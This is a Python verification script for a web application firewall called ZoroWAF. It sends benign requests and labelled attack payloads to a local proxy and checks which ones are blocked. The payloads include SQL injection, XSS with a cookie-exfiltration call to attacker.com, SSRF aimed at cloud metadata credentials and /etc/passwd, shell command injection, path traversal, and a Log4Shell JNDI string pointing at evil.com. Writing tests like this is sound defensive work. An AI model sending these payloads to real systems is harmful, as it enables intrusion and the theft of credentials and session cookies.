"""
ZoroWAF - Live Attack Traffic Simulator & Verification CLI
Sends controlled bursts of real-world attacks (SQLi, XSS, SSRF) and benign requests
against ZoroWAF reverse proxy to demonstrate active mitigation and verify accuracy.
"""
import time
import argparse
import httpx

TEST_VECTORS = [
    # Benign Requests
    {
        "category": "BENIGN",
        "method": "GET",
        "path": "/search?q=wireless+noise+cancelling+headphones",
        "data": None,
        "headers": {},
        "expected_code": 200,
        "description": "Legitimate product search query"
    },
    {
        "category": "BENIGN",
        "method": "GET",
        "path": "/profile?id=42",
        "data": None,
        "headers": {},
        "expected_code": 200,
        "description": "Standard numerical ID lookup"
    },
    {
        "category": "BENIGN",
        "method": "POST",
        "path": "/login",
        "data": {"username": "alex_developer", "password": "SecurePassword123!"},
        "headers": {"Content-Type": "application/json"},
        "expected_code": 401,  # Backend returns 401 for unknown user, but NOT blocked by WAF!
        "description": "Standard login credentials"
    },
    # SQL Injection (SQLI) Vectors
    {
        "category": "SQLI",
        "method": "POST",
        "path": "/login",
        "data": {"username": "admin' OR '1'='1", "password": "x"},
        "headers": {"Content-Type": "application/json"},
        "expected_code": 403,
        "description": "Classic authentication bypass tautology"
    },
    {
        "category": "SQLI",
        "method": "GET",
        "path": "/search?q=laptops' UNION SELECT 1,version(),user(),4--",
        "data": None,
        "headers": {},
        "expected_code": 403,
        "description": "UNION-based information disclosure injection"
    },
    {
        "category": "SQLI",
        "method": "GET",
        "path": "/profile?id=1; WAITFOR DELAY '0:0:5'--",
        "data": None,
        "headers": {},
        "expected_code": 403,
        "description": "Time-based blind SQL injection"
    },
    # Cross-Site Scripting (XSS) Vectors
    {
        "category": "XSS",
        "method": "GET",
        "path": "/search?q=<script>alert(document.cookie)</script>",
        "data": None,
        "headers": {},
        "expected_code": 403,
        "description": "Stored/Reflected script tag injection"
    },
    {
        "category": "XSS",
        "method": "GET",
        "path": "/search?q=<img src=x onerror=alert('XSS')>",
        "data": None,
        "headers": {},
        "expected_code": 403,
        "description": "HTML DOM event handler injection"
    },
    {
        "category": "XSS",
        "method": "POST",
        "path": "/comments",
        "data": {"comment": "<svg onload=fetch('http://attacker.com/?c='+document.cookie)>"},
        "headers": {"Content-Type": "application/json"},
        "expected_code": 403,
        "description": "SVG onload cookie exfiltration vector"
    },
    # Server-Side Request Forgery (SSRF) Vectors
    {
        "category": "SSRF",
        "method": "POST",
        "path": "/fetch_preview",
        "data": {"url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/"},
        "headers": {"Content-Type": "application/json"},
        "expected_code": 403,
        "description": "AWS cloud instance metadata exfiltration"
    },
    {
        "category": "SSRF",
        "method": "POST",
        "path": "/fetch_preview",
        "data": {"url": "http://127.0.0.1:8080/admin"},
        "headers": {"Content-Type": "application/json"},
        "expected_code": 403,
        "description": "Internal loopback admin portal probe"
    },
    {
        "category": "SSRF",
        "method": "POST",
        "path": "/fetch_preview",
        "data": {"url": "file:///etc/passwd"},
        "headers": {"Content-Type": "application/json"},
        "expected_code": 403,
        "description": "Arbitrary local file inclusion protocol vector"
    },
    # Command Injection (CMDI) Vectors
    {
        "category": "CMDI",
        "method": "POST",
        "path": "/ping",
        "data": {"host": "127.0.0.1; cat /etc/passwd"},
        "headers": {"Content-Type": "application/json"},
        "expected_code": 403,
        "description": "OS command injection via semicolon shell chaining"
    },
    {
        "category": "CMDI",
        "method": "POST",
        "path": "/ping",
        "data": {"host": "8.8.8.8 | whoami"},
        "headers": {"Content-Type": "application/json"},
        "expected_code": 403,
        "description": "OS command injection via pipe execution"
    },
    # Path Traversal / LFI Vectors
    {
        "category": "PATH_TRAVERSAL",
        "method": "GET",
        "path": "/download?file=../../../../etc/passwd",
        "data": None,
        "headers": {},
        "expected_code": 403,
        "description": "Unix directory traversal LFI attack"
    },
    {
        "category": "PATH_TRAVERSAL",
        "method": "GET",
        "path": "/download?file=..\\..\\..\\windows\\win.ini",
        "data": None,
        "headers": {},
        "expected_code": 403,
        "description": "Windows directory traversal LFI attack"
    },
    # Evasion & Virtual Patch Vectors
    {
        "category": "EVASION_SQLI",
        "method": "GET",
        "path": "/search?q=1'%20/*!50000UNION*/%20/*!50000SELECT*/%201,2,3--",
        "data": None,
        "headers": {},
        "expected_code": 403,
        "description": "MySQL conditional comment SQLi evasion"
    },
    {
        "category": "VIRTUAL_PATCH",
        "method": "GET",
        "path": "/search?q=hello",
        "data": None,
        "headers": {"User-Agent": "${jndi:ldap://evil.com/Exploit}"},
        "expected_code": 403,
        "description": "Log4Shell CVE-2021-44228 JNDI header injection"
    }
]

def run_simulation(target_url: str = "http://127.0.0.1:8000"):
    print("=" * 80)
    print(f"[*] Starting ZoroWAF Live Verification Suite against: {target_url}")
    print("=" * 80)

    passed_checks = 0
    total_checks = len(TEST_VECTORS)

    client = httpx.Client(base_url=target_url, timeout=5.0)

    for i, test in enumerate(TEST_VECTORS, 1):
        category = test["category"]
        method = test["method"]
        path = test["path"]
        data = test["data"]
        headers = test["headers"]
        exp_code = test["expected_code"]
        desc = test["description"]

        start = time.perf_counter()
        try:
            if method == "GET":
                resp = client.get(path, headers=headers)
            elif method == "POST":
                resp = client.post(path, json=data, headers=headers)
            latency = (time.perf_counter() - start) * 1000.0

            actual_code = resp.status_code
            waf_incident = resp.headers.get("X-ZoroWAF-Incident-ID") or resp.headers.get("X-WAF-Incident-ID", "N/A")
            waf_threat = resp.headers.get("X-ZoroWAF-Threat-Type") or resp.headers.get("X-WAF-Threat", "NONE")

            # Check correctness:
            # If expected 403: actual must be 403.
            # If expected benign (200 or 401 from backend): must NOT be 403.
            if exp_code == 403:
                success = (actual_code == 403)
            else:
                success = (actual_code != 403)

            if success:
                passed_checks += 1
                status_icon = "[PASS]"
                color_code = "\033[92m"  # Green
            else:
                status_icon = "[FAIL]"
                color_code = "\033[91m"  # Red

            reset_code = "\033[0m"

            print(f"{status_icon} #{i:02d} [{category}] {desc}")
            print(f"      Request:  {method} {path}")
            print(f"      Expected: {'BLOCK (403)' if exp_code == 403 else 'ALLOW (Pass to backend)'} | Actual: HTTP {actual_code} ({latency:.1f}ms)")
            if actual_code == 403:
                print(f"      WAF Mitigated: Threat={waf_threat} Incident={waf_incident}")
            print("-" * 80)

        except httpx.ConnectError:
            print(f"[!] ERROR: Could not connect to ZoroWAF at {target_url}.")
            print("    Please ensure ZoroWAF is running via: python run.py")
            return

    accuracy = (passed_checks / total_checks) * 100
    print("\n" + "=" * 80)
    print(f"[+] Simulation Completed: {passed_checks}/{total_checks} Tests Passed ({accuracy:.1f}% Accuracy)")
    print("=" * 80)

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="ZoroWAF Traffic Simulator")
    parser.add_argument("--target", default="http://127.0.0.1:8000", help="Target ZoroWAF URL")
    args = parser.parse_args()
    run_simulation(args.target)
